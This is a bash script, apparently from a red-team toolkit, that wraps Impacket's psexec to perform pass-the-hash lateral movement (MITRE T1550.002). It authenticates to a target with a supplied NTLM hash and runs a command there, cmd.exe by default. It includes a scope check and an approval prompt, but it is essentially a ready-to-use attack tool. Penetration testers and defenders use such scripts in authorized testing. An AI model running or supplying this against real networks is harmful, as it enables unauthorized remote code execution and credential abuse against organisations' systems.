#!/usr/bin/env bash
# Script: Pass-the-Hash Attack
# Role: lateral-movement
# MITRE ATT&CK: T1550.002 - Pass the Hash
# Description: Lateral movement using NTLM hashes with Impacket

set -euo pipefail

readonly SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
readonly PROJECT_ROOT="$(cd "$SCRIPT_DIR/../../.." && pwd)"
readonly ROLE="lateral-movement"
readonly MITRE_TECHNIQUE="T1550.002"
readonly REQUIRES_APPROVAL=true

source "$PROJECT_ROOT/scripts/utils/logger.sh"
source "$PROJECT_ROOT/scripts/utils/validate-scope.sh"

usage() {
    cat << EOF
Usage: $(basename "$0") [OPTIONS]

Description:
    Pass-the-Hash lateral movement using Impacket psexec

Options:
    -t, --target        Target IP
    -u, --username      Username
    -H, --hash          NTLM hash
    -c, --command       Command to execute (default: cmd.exe)

MITRE ATT&CK: $MITRE_TECHNIQUE
Detection: MEDIUM-HIGH
EOF
}

execute() {
    log_warn "Pass-the-Hash to $TARGET as $USERNAME"
    impacket-psexec -hashes ":$HASH" "$USERNAME@$TARGET" "$COMMAND"
}

main() {
    local TARGET="" USERNAME="" HASH="" COMMAND="cmd.exe"
    
    while [[ $# -gt 0 ]]; do
        case $1 in
            -t|--target) TARGET="$2"; shift 2 ;;
            -u|--username) USERNAME="$2"; shift 2 ;;
            -H|--hash) HASH="$2"; shift 2 ;;
            -c|--command) COMMAND="$2"; shift 2 ;;
            *) log_error "Unknown: $1"; exit 1 ;;
        esac
    done
    
    [ -z "$TARGET" ] && { log_error "Target required"; exit 1; }
    validate_target "$TARGET" || exit 1
    
    log_warn "Approval required for lateral movement"
    read -p "Approved? (yes/no): " -r
    [[ ! $REPLY =~ ^[Yy]es$ ]] && exit 1
    
    execute
}

main "$@"
